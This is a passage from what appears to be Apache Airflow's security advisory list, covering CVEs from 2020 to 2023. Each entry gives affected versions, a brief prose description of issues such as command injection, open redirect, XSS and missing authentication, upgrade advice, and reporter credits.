### Description

Apache Airflow, versions before 2.6.3, is affected by a vulnerability that allows an attacker to perform unauthorized file access outside the intended directory structure by manipulating the run_id parameter. This vulnerability is considered low since it requires an authenticated user to exploit it. It is recommended to upgrade to a version that is not affected

### References
* https://github.com/apache/airflow/pull/32293
* https://lists.apache.org/thread/rxddqs76r6rkxsg1n24d029zys67qwwo


### Credits
* Zhipeng Zhang (@Timon8) (finder)
* KietNA from National Cyber Security (NCS) (finder)


## RCE Vulnerability ## { #CVE-2023-22886 }

CVE-2023-22886 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-22886) [\[CVE json\]](./CVE-2023-22886.cve.json) [\[OSV json\]](./CVE-2023-22886.osv.json)



_Last updated: 2023-06-29T09:40:58.058Z_

### Affected

* Apache Airflow JDBC Provider before 4.0.0


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow JDBC Provider.<br><span style="background-color: rgb(255, 255, 255);">Airflow JDBC Provider Connection’s [Connection URL] parameters had no</span><br><span style="background-color: rgb(255, 255, 255);">restrictions, which made it possible to implement RCE attacks via</span><br><span style="background-color: rgb(255, 255, 255);">different type JDBC drivers, obtain airflow server permission.</span><br><p>This issue affects Apache Airflow JDBC Provider: before 4.0.0.<br></p>

### References
* https://lists.apache.org/thread/ynbjwp4n0vzql0xzhog1gkp1ovncf8j3


### Credits
* heart Y (finder)
* happyhacking (finder)


## Arbitrary file read via MySQL provider in Apache Airflow ## { #CVE-2023-22884 }

CVE-2023-22884 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-22884) [\[CVE json\]](./CVE-2023-22884.cve.json) [\[OSV json\]](./CVE-2023-22884.osv.json)



_Last updated: 2023-01-21T13:02:09.736Z_

### Affected

* Apache Airflow before 2.5.1
* Apache Airflow MySQL Provider before 4.0.0


### Description

Improper Neutralization of Special Elements used in a Command ('Command Injection') vulnerability in Apache Software Foundation Apache Airflow, Apache Software Foundation Apache Airflow MySQL Provider.<p>This issue affects Apache Airflow: before 2.5.1; Apache Airflow MySQL Provider: before 4.0.0.</p>

### References
* https://github.com/apache/airflow/pull/28811
* https://lists.apache.org/thread/0l0j3nt0t7fzrcjl2ch0jgj6c58kxs5h


### Credits
* Son Tran from VNPT - VCI (reporter)


## Security vulnerability on AirFlow Connections ## { #CVE-2022-46651 }

CVE-2022-46651 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-46651) [\[CVE json\]](./CVE-2022-46651.cve.json) [\[OSV json\]](./CVE-2022-46651.osv.json)



_Last updated: 2023-07-12T09:16:59.771Z_

### Affected

* Apache Airflow before 2.6.3


### Description

Apache Airflow, versions before 2.6.3, is affected by a vulnerability that allows an unauthorized actor to gain access to sensitive information in Connection edit view. This vulnerability is considered low since it requires someone with access to Connection resources specifically updating the connection to exploit it. Users should upgrade to version 2.6.3 or later which has removed the vulnerability.<br>

### References
* https://github.com/apache/airflow/pull/32309
* https://lists.apache.org/thread/n45h3y82og125rnlgt6rbm9szfb6q24d


## Hive Provider RCE vulnerability with hive_cli_params ## { #CVE-2022-46421 }

CVE-2022-46421 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-46421) [\[CVE json\]](./CVE-2022-46421.cve.json) [\[OSV json\]](./CVE-2022-46421.osv.json)



_Last updated: 2022-12-20T10:18:24.768Z_

### Affected

* Apache Airflow Hive Provider before 5.0.0


### Description

Improper Neutralization of Special Elements used in a Command ('Command Injection') vulnerability in Apache Software Foundation Apache Airflow Hive Provider.<p>This issue affects Apache Airflow Hive Provider: before 5.0.0.</p>

### References
* https://github.com/apache/airflow/pull/28101
* https://lists.apache.org/thread/09twdoyoybldlfj5gvk0qswtofh0rmp4


### Credits
* id_No2015429 of 3H Security Team (finder)


## Apache Airflow: Open redirect during login ## { #CVE-2022-45402 }

CVE-2022-45402 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-45402) [\[CVE json\]](./CVE-2022-45402.cve.json) [\[OSV json\]](./CVE-2022-45402.osv.json)



_Last updated: 2022-11-15T08:49:17.848Z_

### Affected

* Apache Airflow from unspecified before 2.4.3


### Description

In Apache Airflow versions prior to 2.4.3, there was an open redirect in the webserver's `/login` endpoint.

### References
* https://github.com/apache/airflow/pull/27576
* https://lists.apache.org/thread/nf4xrkoo6c81g6fdn4vj8k9x2686o9nh


### Credits
* The Apache Airflow PMC would like to thank Bugra Eskici for reporting this issue.


## Apache Airflow prior to 2.4.2 has an open redirect ## { #CVE-2022-43985 }

CVE-2022-43985 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-43985) [\[CVE json\]](./CVE-2022-43985.cve.json) [\[OSV json\]](./CVE-2022-43985.osv.json)



_Last updated: 2022-11-02T08:40:14.097Z_

### Affected

* Apache Airflow from unspecified before 2.4.2


### Description

In Apache Airflow versions prior to 2.4.2, there was an open redirect in the webserver's `/confirm` endpoint.

### References
* https://github.com/apache/airflow/pull/27143
* https://lists.apache.org/thread/m13y9s5kw92fw9l8j4qd85h0txp4kfcq


### Credits
* The Apache Airflow PMC would like to thank Axel Chong (@Haxatron) [https://hackerone.com/haxatron1] for reporting this issue.


## Apache Airflow prior to 2.4.2 allows reflected XSS via Origin Query Argument in URL ## { #CVE-2022-43982 }

CVE-2022-43982 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-43982) [\[CVE json\]](./CVE-2022-43982.cve.json) [\[OSV json\]](./CVE-2022-43982.osv.json)



_Last updated: 2022-11-02T08:37:19.773Z_

### Affected

* Apache Airflow from unspecified before 2.4.2


### Description

In Apache Airflow versions prior to 2.4.2, the "Trigger DAG with config" screen was susceptible to XSS attacks via the `origin` query argument.

### References
* https://github.com/apache/airflow/pull/27143
* https://lists.apache.org/thread/vqnvdrfsw9z7v7c46qh3psjgr7wy959l


### Credits
* The Apache Airflow PMC would like to thank id_No2015429 of 3H Security Team for reporting this issue.


## Session still functional after user is deactivated ## { #CVE-2022-41672 }

CVE-2022-41672 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-41672) [\[CVE json\]](./CVE-2022-41672.cve.json) [\[OSV json\]](./CVE-2022-41672.osv.json)



_Last updated: 2022-10-07T06:56:43.156Z_

### Affected

* Apache Airflow from unspecified through 2.4.0


### Description

In Apache Airflow, prior to version 2.4.1, deactivating a user wouldn't prevent an already authenticated user from being able to continue using the UI or API.

### References
* https://github.com/apache/airflow/pull/26635
* https://lists.apache.org/thread/ohf3pvd3dftb8zb01yngbn1jtkq5m08y


### Credits
* The Apache Airflow PMC would like to thank Axel Chong (@Haxatron) for reporting this issue.


## Apache Airflow Hive Provider vulnerability (command injection via hive_cli connection) ## { #CVE-2022-41131 }

CVE-2022-41131 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-41131) [\[CVE json\]](./CVE-2022-41131.cve.json) [\[OSV json\]](./CVE-2022-41131.osv.json)



_Last updated: 2022-11-22T09:38:16.454Z_

### Affected

* Apache Airflow Hive Provider from unspecified before 4.1.0
* Apache Airflow at 2.3.0


### Description

Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') vulnerability in Apache Airflow Hive Provider, Apache Airflow allows an attacker to execute arbtrary commands in the task execution context, without write access to DAG files. This issue affects Hive Provider versions prior to 4.1.0. It also impacts any Apache Airflow versions prior to 2.3.0 in case HIve Provider is installed (Hive Provider 4.1.0 can only be installed for Airflow 2.3.0+). Note that you need to manually install the HIve Provider version 4.1.0 in order to get rid of the vulnerability on top of Airflow 2.3.0+ version that has lower version of the Hive Provider installed).


### References
* https://github.com/apache/airflow/pull/27647
* https://lists.apache.org/thread/wwo3qp0z8gv54yzn7hr04wy4n8gb0vhl


### Credits
* Apache Airflow PMC wants to thank id_No2015429 of 3H Security Team for reporting the issue.


## Apache Airflow Spark Provider RCE that bypass restrictions to read arbitrary files ## { #CVE-2022-40954 }

CVE-2022-40954 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-40954) [\[CVE json\]](./CVE-2022-40954.cve.json) [\[OSV json\]](./CVE-2022-40954.osv.json)



_Last updated: 2022-11-22T09:40:32.614Z_

### Affected

* Apache Airflow Spark Provider from unspecified before 4.0.0
* Apache Airflow from unspecified before 2.3.0


### Description

Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') vulnerability in Apache Airflow Spark Provider, Apache Airflow allows an attacker to read arbtrary files in the task execution context, without write access to DAG files. This issue affects Spark Provider versions prior to 4.0.0. It also impacts any Apache Airflow versions prior to 2.3.0 in case Spark Provider is installed (Spark Provider 4.0.0 can only be installed for Airflow 2.3.0+). Note that you need to manually install the Spark Provider version 4.0.0 in order to get rid of the vulnerability on top of Airflow 2.3.0+ version that has lower version of the Spark Provider installed).

### References
* https://github.com/apache/airflow/pull/27646
* https://lists.apache.org/thread/0tmdlnmjs5t4gsx5fy73tb6zd3jztq45


### Credits
* Apache Airflow PMC wants to thank id_No2015429 of 3H Security Team for reporting the issue.


## Open Redirect ## { #CVE-2022-40754 }

CVE-2022-40754 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-40754) [\[CVE json\]](./CVE-2022-40754.cve.json) [\[OSV json\]](./CVE-2022-40754.osv.json)



_Last updated: 2022-09-21T07:22:31.671Z_

### Affected

* Apache Airflow from unspecified before 2.4.0


### Description

In Apache Airflow 2.3.0 through 2.3.4, there was an open redirect in the webserver's `/confirm` endpoint.

### References
* https://github.com/apache/airflow/pull/26409
* https://lists.apache.org/thread/cn098dcp5x3c402xrb06p3l7nz5goffm


### Credits
* The Apache Airflow PMC would like to thank Konstantin Weddige (Lutra Security) for reporting this issue.


## Format String Vulnerability ## { #CVE-2022-40604 }

CVE-2022-40604 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-40604) [\[CVE json\]](./CVE-2022-40604.cve.json) [\[OSV json\]](./CVE-2022-40604.osv.json)



_Last updated: 2022-09-21T07:22:50.780Z_

### Affected

* Apache Airflow from unspecified before 2.4.0


### Description

In Apache Airflow 2.3.0 through 2.3.4, part of a url was unnecessarily formatted, allowing for possible information extraction.

### References
* https://github.com/apache/airflow/pull/26337
* https://lists.apache.org/thread/z20x8m16fnhxdkoollv53w1ybsts687t


### Credits
* The Apache Airflow PMC would like to thank L3yx of Syclover Security Team for reporting this issue.


## Apache Airlfow Pig Provider RCE ## { #CVE-2022-40189 }

CVE-2022-40189 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-40189) [\[CVE json\]](./CVE-2022-40189.cve.json) [\[OSV json\]](./CVE-2022-40189.osv.json)



_Last updated: 2022-11-22T09:39:35.331Z_

### Affected

* Apache Airlfow Pig Provider from unspecified before 4.0.0
* Apache Airflow  from unspecified before 2.3.0


### Description

Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') vulnerability in Apache Airflow Pig Provider, Apache Airflow allows an attacker to control commands executed in the task execution context, without write access to DAG files. This issue affects Pig Provider versions prior to 4.0.0. It also impacts any Apache Airflow versions prior to 2.3.0 in case Pig Provider is installed (Pig Provider 4.0.0 can only be installed for Airflow 2.3.0+). Note that you need to manually install the Pig Provider version 4.0.0 in order to get rid of the vulnerability on top of Airflow 2.3.0+ version.

### References
* https://github.com/apache/airflow/pull/27644
* https://lists.apache.org/thread/yxnfzfw2w9pj5s785k3rlyly4y44sd15


### Credits
* Apache Airflow PMC wants to thank id_No2015429 of 3H Security Team for reporting the issue.


## Apache Airflow <2.4.0 has an RCE in a bash example ## { #CVE-2022-40127 }

CVE-2022-40127 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-40127) [\[CVE json\]](./CVE-2022-40127.cve.json) [\[OSV json\]](./CVE-2022-40127.osv.json)



_Last updated: 2022-11-14T09:30:08.330Z_

### Affected

* Apache Airflow from Apache Airflow before 2.4.0


### Description

A vulnerability in Example Dags of Apache Airflow allows an attacker with UI access who can trigger DAGs, to execute arbitrary commands via manually provided run_id parameter.  This issue affects Apache Airflow Apache Airflow versions prior to 2.4.0.

### References
* https://github.com/apache/airflow/pull/25960
* https://lists.apache.org/thread/cf132hgm6jvzvsbpsozl3plf1r4cwysy


### Credits
* Apache Airflow PMC would like to thank L3yx of Syclover Security Team.


## Apache Airflow Pinot provider allowed Command Injection ## { #CVE-2022-38649 }

CVE-2022-38649 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-38649) [\[CVE json\]](./CVE-2022-38649.cve.json) [\[OSV json\]](./CVE-2022-38649.osv.json)



_Last updated: 2022-11-22T09:35:10.175Z_

### Affected

* Apache Airflow Pinot Provider from unspecified before 4.0.0
* Apache Airflow from unspecified before 2.3.0


### Description

Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') vulnerability in Apache Airflow Pinot Provider, Apache Airflow allows an attacker to control commands executed in the task execution context, without write access to DAG files. This issue affects Apache Airflow Pinot Provider versions prior to 4.0.0. It also impacts any Apache Airflow versions prior to 2.3.0 in case Apache Airflow Pinot Provider is installed (Apache Airflow Pinot Provider 4.0.0 can only be installed for Airflow 2.3.0+). Note that you need to manually install the Pinot Provider version 4.0.0 in order to get rid of the vulnerability on top of Airflow 2.3.0+ version.

### References
* https://github.com/apache/airflow/pull/27641
* https://lists.apache.org/thread/033o1gbc4ly6dpd2xf1o201v56fbl4dz


### Credits
* Apache Airflow PMC wants to thank id_No2015429 of 3H Security Team for reporting the issue.


## Docker Provider <3.0 RCE vulnerability in example dag ## { #CVE-2022-38362 }

CVE-2022-38362 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-38362) [\[CVE json\]](./CVE-2022-38362.cve.json) [\[OSV json\]](./CVE-2022-38362.osv.json)



_Last updated: 2022-08-16T14:05:03.199Z_

### Affected

* Apache Airflow from Apache Airflow Docker Provider before 3.0.0


### Description

Apache Airflow Docker's Provider prior to 3.0.0 shipped with an example DAG that was vulnerable to (authenticated) remote code exploit of code on the Airflow worker host.


### References
* https://lists.apache.org/thread/614p38nf4gbk8xhvnskj9b1sqo2dknkb


### Credits
* Thanks to Kai Zhao of 3H Secruity Team for reporting this


## Overly permissive umask for daemons ## { #CVE-2022-38170 }

CVE-2022-38170 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-38170) [\[CVE json\]](./CVE-2022-38170.cve.json) [\[OSV json\]](./CVE-2022-38170.osv.json)



_Last updated: 2022-09-02T07:07:24.352Z_

### Affected

* Apache Airflow from Apache Airflow through 2.3.3


### Description

In Apache Airflow prior to 2.3.4, an insecure umask was configured for numerous Airflow components when running with the  `--daemon` flag which could result in a race condition giving world-writable files in the Airflow home directory and allowing local users to expose arbitrary file contents via the webserver.

### References
* https://lists.apache.org/thread/zn8mbbb1j2od5nc9zhrvb7rpsrg1vvzv


### Credits
* The Apache Airflow PMC would like to thank Harry Sintonen for reporting this issue.


## Session Fixation ## { #CVE-2022-38054 }

CVE-2022-38054 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-38054) [\[CVE json\]](./CVE-2022-38054.cve.json) [\[OSV json\]](./CVE-2022-38054.osv.json)



_Last updated: 2022-09-13T08:39:38.357Z_

### Affected

* Apache Airflow from 2.2.4 before Apache Airflow*


### Description

In Apache Airflow versions 2.2.4 through 2.3.3, the `database` webserver session backend was susceptible to session fixation.

### References
* https://lists.apache.org/thread/rsd3h89xdp16rg0ltovx3m7q3ypkxsbb


### Credits
* The Apache Airflow PMC would like to thank Kai Zhao for reporting this issue.
* Additoinally we would like to thank Ali Al-Habsi for independently discovering and reporting this issue.


## Apache Airflow prior to 2.3.1 may include sensitive values in rendered template ## { #CVE-2022-27949 }

CVE-2022-27949 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-27949) [\[CVE json\]](./CVE-2022-27949.cve.json) [\[OSV json\]](./CVE-2022-27949.osv.json)



_Last updated: 2022-11-15T11:12:08.938Z_

### Affected

* Apache Airflow from unspecified before 2.3.1


### Description

A vulnerability in UI of Apache Airflow allows an attacker to view unmasked secrets in rendered template values for tasks which were not executed (for example when they were depending on past and previous instances of the task failed). This issue affects Apache Airflow prior to 2.3.1.

### References
* https://github.com/apache/airflow/pull/22754
* https://lists.apache.org/thread/n38oc5obb48600fsvnbopxcs0jpbp65p


### Credits
* Apache Airflow PMC would like to thank James Srinivasan for reporting it.


## Apache Airflow: RCE in example DAGs ## { #CVE-2022-24288 }

CVE-2022-24288 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2022-24288) [\[CVE json\]](./CVE-2022-24288.cve.json) [\[OSV json\]](./CVE-2022-24288.osv.json)



_Last updated: 2022-02-25T08:21:43.680Z_

### Affected

* Apache Airflow from unspecified before 2.2.4


### Description

In Apache Airflow, prior to version 2.2.4, some example DAGs did not properly sanitize user-provided params, making them susceptible to OS Command Injection from the web UI.

### References
* https://lists.apache.org/thread/dbw5ozcmr0h0lhs0yjph7xdc64oht23t


### Credits
* The Apache Airflow PMC would like to thank Kai Zhao of the TToU Security Team for reporting this issue.


## Apache Airflow: Creating DagRuns didn't respect Dag-level permissions in the Webserver ## { #CVE-2021-45230 }

CVE-2021-45230 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-45230) [\[CVE json\]](./CVE-2021-45230.cve.json) [\[OSV json\]](./CVE-2021-45230.osv.json)



_Last updated: 2022-01-20T09:06:03.334Z_

### Affected

* Apache Airflow at Apache Airflow 1.10 1.10.0 to 1.10.15
* Apache Airflow from Apache Airflow 2 before 2.2.0


### Description

In Apache Airflow prior to 2.2.0.  This CVE applies to a specific case where a User who has "can_create" permissions on DAG Runs can create Dag Runs for dags that they don't have "edit" permissions for. 



### References
* https://lists.apache.org/thread/m778ojn0k595rwco4ht9wjql89mjoxnl


### Credits
* Apache Airflow PMC would like to thank Franco Cano Erazo for reporting this issue.


## Apache Airflow: Reflected XSS via Origin Query Argument in URL ## { #CVE-2021-45229 }

CVE-2021-45229 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-45229) [\[CVE json\]](./CVE-2021-45229.cve.json) [\[OSV json\]](./CVE-2021-45229.osv.json)



_Last updated: 2022-02-25T08:21:17.026Z_

### Affected

* Apache Airflow from unspecified before 2.2.4


### Description

It was discovered that the "Trigger DAG with config" screen was susceptible to XSS attacks via the `origin` query argument.

This issue affects Apache Airflow versions 2.2.3 and below. 

### References
* https://lists.apache.org/thread/phx76cgtmhwwdy780rvwhobx8qoy4bnk


### Credits
* The Apache Airflow PMC would like to thank both Bogdan Kurinnoy of the Samsung R&D Institute Ukraine (SRK) and Ali Al-Habsi of Accellion for independently discovering and reporting this issue.


## Apache Airflow: Variable Import endpoint missed authentication check ## { #CVE-2021-38540 }

CVE-2021-38540 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-38540) [\[CVE json\]](./CVE-2021-38540.cve.json) [\[OSV json\]](./CVE-2021-38540.osv.json)



_Last updated: 2021-09-09T14:59:44.637Z_

### Affected

* Apache Airflow from Apache Airflow  before 2.1.3


### Description

The variable import endpoint was not protected by authentication in Airflow >=2.0.0, <2.1.3. This allowed unauthenticated users to hit that endpoint to add/modify Airflow variables used in DAGs, potentially
resulting in a denial of service, information disclosure or remote code execution.

This issue affects Apache Airflow >=2.0.0, <2.1.3.

### References
* https://lists.apache.org/thread.html/rb34c3dd1a815456355217eef34060789f771b6f77c3a3dec77de2064%40%3Cusers.airflow.apache.org%3E


### Credits
* Apache Airflow would like to thank Nathan Jones, National Australia Bank’s Offensive Security Team


## No Authentication on Logging Server ## { #CVE-2021-35936 }

CVE-2021-35936 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-35936) [\[CVE json\]](./CVE-2021-35936.cve.json) [\[OSV json\]](./CVE-2021-35936.osv.json)



_Last updated: 2021-08-16T07:22:38.757Z_

### Affected

* Apache Airflow from Apache Airflow before 2.1.2


### Description

If remote logging is not used, the worker (in the case of CeleryExecutor) or the scheduler (in the case of LocalExecutor) runs a Flask logging server and is listening on a specific port and also binds on 0.0.0.0 by default.
This logging server had no authentication and allows reading log files of DAG jobs.

This issue affects Apache Airflow < 2.1.2.

### References
* https://lists.apache.org/thread.html/r53d6bd7b0a66f92ddaf1313282f10fec802e71246606dd30c16536df%40%3Cusers.airflow.apache.org%3E


### Credits
* Apache Airflow would like to thank Dolev Farhi for reporting this issue.


## Apache Airflow Reflected XSS via Origin Query Argument in URL ## { #CVE-2021-28359 }

CVE-2021-28359 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-28359) [\[CVE json\]](./CVE-2021-28359.cve.json) [\[OSV json\]](./CVE-2021-28359.osv.json)



_Last updated: 2021-05-02T07:52:16.051Z_

### Affected

* Apache Airflow at 2.0.0
* Apache Airflow at 2.0.1
* Apache Airflow from Apache Airflow before 1.10.15


### Description

The "origin" parameter passed to some of the endpoints like '/trigger' was vulnerable to XSS exploit. This issue affects Apache Airflow versions <1.10.15 in 1.x series and affects 2.0.0 and 2.0.1 and 2.x series.

This is the same as CVE-2020-13944 & CVE-2020-17515 but the implemented fix did not fix the issue completely. Update to Airflow 1.10.15 or 2.0.2.

Please also update your Python version to the latest available PATCH releases of the installed MINOR versions, example update to Python 3.6.13 if you are on Python 3.6. (Those contain the fix for CVE-2021-23336 https://nvd.nist.gov/vuln/detail/CVE-2021-23336).

### References
* https://lists.apache.org/thread.html/ra8ce70088ba291f358e077cafdb14d174b7a1ce9a9d86d1b332d6367%40%3Cusers.airflow.apache.org%3E


### Credits
* Vasileios Daskalakis


## Apache Airflow: Lineage API endpoint for Experimental API missed authentication check ## { #CVE-2021-26697 }

CVE-2021-26697 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-26697) [\[CVE json\]](./CVE-2021-26697.cve.json) [\[OSV json\]](./CVE-2021-26697.osv.json)



_Last updated: 2021-02-17T14:10:43.736Z_

### Affected

* Apache Airflow at 2.0.0


### Description

The lineage endpoint of the deprecated Experimental API was not protected by authentication in Airflow 2.0.0. This allowed unauthenticated users to hit that endpoint.

This is low-severity issue as the attacker needs to be aware of certain parameters to pass to that endpoint and even after can just get some metadata about a DAG and a Task.

This issue affects Apache Airflow 2.0.0.

### References
* https://lists.apache.org/thread.html/re21fec81baea7a6d73b0b5d31efd07cc02c61f832e297f65bb19b519%40%3Cusers.airflow.apache.org%3E


### Credits
* Apache Airflow would like to thank Ian Carroll for reporting this issue.


## CWE-284 Improper Access Control on Configurations Endpoint for the Stable API ## { #CVE-2021-26559 }

CVE-2021-26559 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2021-26559) [\[CVE json\]](./CVE-2021-26559.cve.json) [\[OSV json\]](./CVE-2021-26559.osv.json)



_Last updated: 2021-02-17T13:18:02.283Z_

### Affected

* Apache Airflow at 2.0.0


### Description

Improper Access Control on Configurations Endpoint for the Stable API of Apache Airflow allows users with Viewer or User role to get Airflow Configurations including sensitive information even when `[webserver] expose_config` is set to `False` in `airflow.cfg`. 

This allowed a privilege escalation attack.

This issue affects Apache Airflow 2.0.0.

### References
* https://lists.apache.org/thread.html/r3b3787700279ec361308cbefb7c2cce2acb26891a12ce864e4a13c8d%40%3Cusers.airflow.apache.org%3E


### Credits
* Apache Airflow would like to thank Ian Carroll for reporting this issue.


##  ## { #CVE-2020-17526 }

CVE-2020-17526 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2020-17526) [\[CVE json\]](./CVE-2020-17526.cve.json) [\[OSV json\]](./CVE-2020-17526.osv.json)



_Last updated: 2020-12-21T16:43:50.352Z_

### Affected

* Apache Airflow from Apache Airflow before 1.10.14


### Description

Incorrect Session Validation in Apache Airflow Webserver versions prior to 1.10.14 with default config allows a malicious airflow user on site A where they log in normally, to access unauthorized Airflow Webserver on Site B through the session from Site A.  This does not affect users who have changed the default value for `[webserver] secret_key` config.

### References
* https://lists.apache.org/thread.html/rbeeb73a6c741f2f9200d83b9c2220610da314810c4e8c9cf881d47ef%40%3Cusers.airflow.apache.org%3E


### Credits
* Junghan Lee of Deliveryhero Korea Security Team


##  ## { #CVE-2020-17515 }

CVE-2020-17515 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2020-17515) [\[CVE json\]](./CVE-2020-17515.cve.json) [\[OSV json\]](./CVE-2020-17515.osv.json)



_Last updated: 2020-12-11T13:35:28.574Z_

### Affected

* Apache Airflow from Apache Airflow before 1.10.13


### Description

The "origin" parameter passed to some of the endpoints like '/trigger' was vulnerable to XSS exploit. This issue affects Apache Airflow versions prior to 1.10.13.

This is same as CVE-2020-13944 but the implemented fix in Airflow 1.10.13 did not fix the issue completely.

### References
* https://lists.apache.org/thread.html/r4656959c8ed06c1f6202d89aa4e67b35ad7bdba5a666caff3fea888e%40%3Cusers.airflow.apache.org%3E


### Credits
* Ali Abdulwahab Ali Al-habsi of Accellion


##  ## { #CVE-2020-17513 }

CVE-2020-17513 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2020-17513) [\[CVE json\]](./CVE-2020-17513.cve.json) [\[OSV json\]](./CVE-2020-17513.osv.json)



_Last updated: 2020-12-14T09:36:02.746Z_

### Affected

* Apache Airflow from Apache Airflow before 1.10.13


### Description

In Apache Airflow versions prior to 1.10.13, the Charts and Query View of the old (Flask-admin based) UI were vulnerable for SSRF attack.

### References
* https://lists.apache.org/thread.html/rb3647269f07cc2775ca6568cbfd4994d862c842a58120d2aba9c658a%40%3Cusers.airflow.apache.org%3E


##  ## { #CVE-2020-17511 }

CVE-2020-17511 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2020-17511) [\[CVE json\]](./CVE-2020-17511.cve.json) [\[OSV json\]](./CVE-2020-17511.osv.json)



_Last updated: 2020-12-14T09:35:45.373Z_

### Affected

* Apache Airflow from Apache Airflow before 1.10.13


### Description

In Airflow versions prior to 1.10.13, when creating a user using airflow CLI, the password gets logged in plain text in the Log table in Airflow Metadatase. Same happened when creating a Connection with a password field.


### References
* https://lists.apache.org/thread.html/ree782a29d927b96bf0b39fb92e2f1f09ea3112a985f7a08ce93765ac%40%3Cusers.airflow.apache.org%3E


### Credits
* Ali Al-Habsi of Accellion
